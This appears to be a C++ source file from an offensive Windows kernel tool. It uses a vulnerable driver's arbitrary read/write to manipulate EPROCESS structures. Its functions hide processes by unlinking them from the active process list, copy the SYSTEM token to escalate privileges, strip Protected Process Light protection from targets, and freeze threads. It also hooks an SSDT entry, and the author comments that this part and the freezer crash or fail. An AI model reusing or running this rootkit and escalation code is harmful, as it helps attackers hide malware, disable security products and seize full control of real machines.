#include "eprocess.h"

//thx for reading my code ;)

UINT64 admineprocess(VulnerableDriver& driver, const kerneloffsets& offsets) {
    //code to get sedebug priv in current process
    HANDLE hToken;
    LUID luid;
    TOKEN_PRIVILEGES tp;

    OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &hToken);
    LookupPrivilegeValue(NULL, SE_DEBUG_NAME, &luid);

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
    CloseHandle(hToken);

    //getting ntobase
    UINT64 ntobase = 0;
    LPVOID drivers[1024];
    DWORD filler;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &filler)) {
        ntobase = reinterpret_cast<uint64_t>(drivers[0]);
    }
    else {
        printf("need to run as admin.\n");
    }
    UINT64 ps_system_pointer = ntobase + offsets.PsInitialSystemProcess;
    UINT64 result;

    driver.Read(&result, ps_system_pointer, 0x8);
    printf("Found EPROCESS struct using sedbg at %llx", result);
    return result;
}


UINT64 getprocessbypid(VulnerableDriver& driver, UINT64 pid, const kerneloffsets& offsets)
{
    UINT64 listEntry = driver.GetEPROCESS();

    if (listEntry == 0) {
        printf("Need to run as admin, you do not provide an EPROCESS struct. Finding struct now.\n");
        listEntry = admineprocess(driver, offsets);
    }

    UINT64 firstEntry = listEntry;

    while (true)
    {
        UINT64 currentpid;
        driver.Read(&currentpid, listEntry + offsets.EP_UniqueProcessId, 0x8);
        if (currentpid == pid) {
            return listEntry;
        }
        driver.Read(&listEntry, listEntry + offsets.EP_ActiveProcessLinks, 0x8);

        listEntry -= offsets.EP_ActiveProcessLinks;

        if (listEntry == firstEntry)
            break;
    }
    return NULL;
}



void hideprocessbypid(VulnerableDriver& driver, UINT64 pid, const kerneloffsets& offsets) {

    // patching linked list.
    UINT64 entrytomodify = getprocessbypid(driver, pid, offsets);
    UINT64 forward;
    driver.Read(&forward, entrytomodify + offsets.EP_ActiveProcessLinks, 0x8);

    UINT64 backward;
    driver.Read(&backward, entrytomodify + offsets.EP_ActiveProcessLinks + 0x8, 0x8);
    // go forward -> then patch the backward to = the backward

    // go backwards -> patch the forwards  to the forwards 

    // walk the forwards and patch
    // forward patch should be the same
    driver.Write(forward + 0x8, backward);
    driver.Write(backward, forward);
}




void tokenupgrader(VulnerableDriver& driver, UINT64 pid, const kerneloffsets& offsets) {
    UINT64 processtoupgrade = getprocessbypid(driver, pid, offsets);

    UINT64 systemeprocess = getprocessbypid(driver, 4, offsets);

    UINT64 systemtoken;
    driver.Read(&systemtoken, systemeprocess + offsets.EP_Token, 0x8);

    driver.Write(processtoupgrade + offsets.EP_Token, systemtoken);
    //this should work
}

void tokenupgradebyaddr(VulnerableDriver& driver, UINT64 addr, const kerneloffsets& offsets) {
    UINT64 systemeprocess = getprocessbypid(driver, 4, offsets);
    UINT64 systemtoken;
    driver.Read(&systemtoken, systemeprocess + offsets.EP_Token, 0x8);
    driver.Write(addr + offsets.EP_Token, systemtoken);
}

void unhidebyaddr(VulnerableDriver& driver, UINT64 addr, const kerneloffsets& offsets) { //puts the address after system bc thats stable i guess
    UINT64 systemeprocess = getprocessbypid(driver, 4, offsets);
    UINT64 sysflink;
    driver.Read(&sysflink, systemeprocess + offsets.EP_ActiveProcessLinks, 0x8);
    //patching your own program by changing the blink -> the flink of system
    driver.Write(addr + offsets.EP_ActiveProcessLinks + 0x8, systemeprocess + offsets.EP_ActiveProcessLinks); //was 1d8
    //now patch your flink -> the old flink
    driver.Write(addr + offsets.EP_ActiveProcessLinks, sysflink);
    //patch the old flink's blink to your own flink. 
    driver.Write(sysflink + 0x8, addr + offsets.EP_ActiveProcessLinks);
    //patching the system process, changes flink -> my own flink
    driver.Write(systemeprocess + offsets.EP_ActiveProcessLinks, addr + offsets.EP_ActiveProcessLinks);
}

UINT64 getntoskrnlbase(VulnerableDriver& driver, const kerneloffsets& offsets) {

    LPVOID drivers[1024];
    DWORD filler;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &filler)){
        return (UINT64)drivers[0];
    }
}

UINT64 getkrnlbase(VulnerableDriver& driver, const kerneloffsets& offsets, const char* targetName) {
    DWORD myPid = GetCurrentProcessId();
    tokenupgrader(driver, myPid, offsets);
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded)) {
        for (int i = 0; i < (cbNeeded / sizeof(drivers[0])); i++) {
            char szDriver[256];
            if (GetDeviceDriverBaseNameA(drivers[i], szDriver, sizeof(szDriver)) && _stricmp(szDriver, targetName) == 0) {
                return (UINT64)drivers[i];
            }
        }
    }
    return 0;
}




void removeppl(VulnerableDriver& driver, UINT64 pid, const kerneloffsets& offsets) {
    UINT64 target = getprocessbypid(driver, pid, offsets);
    

    UINT64 siglvl;
    driver.Read(&siglvl, target + offsets.EP_SignatureLevel, 0x8);

    printf("overwriting signature level, section signature, and ps_protection here: %016llx\n", siglvl);

    siglvl &= ~0xFFFFFFULL;
    printf("signature new val: %016llx\n", siglvl);

    driver.Write(target + offsets.EP_SignatureLevel, siglvl);
    printf("done\n");

}



//everything below this line bluescreens right now or is nonfunctional. 
//the freezers dont work :( ssdt hijack bluescreens, trying to implement an 

void freezer(VulnerableDriver& driver, UINT64 pid, bool freeze, const kerneloffsets& offsets) {
    UINT64 target = getprocessbypid(driver, pid, offsets);

    UINT64 head = target + offsets.EP_ThreadListHead;  //ep thread list head

    UINT64 currentflink;
    
    driver.Read(&currentflink, head, 0x8);

    while (currentflink != head && currentflink != 0) {


     UINT64 ethread = currentflink - offsets.ET_ThreadListEntry; //get base of curent thread ep/kthread same thing. 

     UINT64 block = 0;
     driver.Read(&block, ethread + offsets.KT_SuspendCount, 0x8); //location of suspend area 
     if (freeze) {
         block = (block & 0xFFFFFFFFFFFFFF00) | 0x01;
     }
     else {
         block = (block & 0xFFFFFFFFFFFFFF00) | 0x00;
     }

     printf("suspended current amount: %016llx\n", block);
     driver.Write(ethread + offsets.KT_SuspendCount, block);

            
     driver.Read(&currentflink, currentflink, 0x8); //flink of thread 
    }
}

void ssdt(VulnerableDriver& driver, UINT64 pid, bool freeze, const kerneloffsets& offsets) {
    UINT64 ntobase = getntoskrnlbase(driver, offsets);
    UINT64 kesdt = ntobase + offsets.KeServiceDescriptorTable;
    UINT64 kesdtbase = 0;

    //  Get the SSDT Array Base (8-byte read is fine here)
    driver.Read(&kesdtbase, kesdt, 0x8);
    printf("[+] ssdt struct: %016llx, services: %016llx\n", kesdt, kesdtbase);

    UINT64 target = ntobase + offsets.PsSuspendProcess;
    INT64 delta = (INT64)(target - kesdtbase);

    UINT32 sysno = offsets.Syscall_NtSetQuotaInformationFile;
    UINT64 entry_address = kesdtbase + (sysno * 4);

    UINT64 block = 0;
    driver.Read(&block, entry_address, 0x8);

    // original entry
    UINT32 orig_entry = (UINT32)(block & 0xFFFFFFFF);

    // shift delta left
    UINT32 new_entry = ((UINT32)delta << 4) | (orig_entry & 0xF);

    printf("[*] Original Entry: 0x%08X\n", orig_entry);
    printf("[*] Hooked Entry:   0x%08X\n", new_entry);

    // and and or it
    UINT64 write_block = (block & 0xFFFFFFFF00000000) | new_entry;

    // write back
    driver.Write(entry_address, write_block);

// trigger syscall here, ez. 

    driver.Write(entry_address, block);
}